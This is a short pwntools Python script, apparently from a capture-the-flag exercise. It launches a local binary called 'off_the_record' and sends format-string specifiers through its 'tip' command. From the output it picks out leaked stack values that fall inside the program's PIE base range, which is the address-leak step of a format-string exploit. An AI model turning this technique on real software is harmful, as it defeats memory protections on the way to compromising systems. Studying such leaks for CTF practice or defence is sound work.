from pwn import *
import os
context.log_level='error'
exe=os.path.abspath('./off_the_record')
p=process(exe)
base=p.libs()[exe]
print('PIE base=%#x'%base)
p.recvuntil(b']> ')
p.sendline(b'tip ' + b' '.join(b'%%%d$p'%i for i in range(100,160)))
p.recvuntil(b'[PRINTED]: ')
line=p.recvuntil(b'\n',drop=True).decode()
vals=line.split()
for i,v in enumerate(vals):
    n=100+i
    try: x=int(v,16)
    except: continue
    if base <= x < base+0x6000:
        print('arg %d => %#x  (base+%#x)'%(n,x,x-base))
p.close()
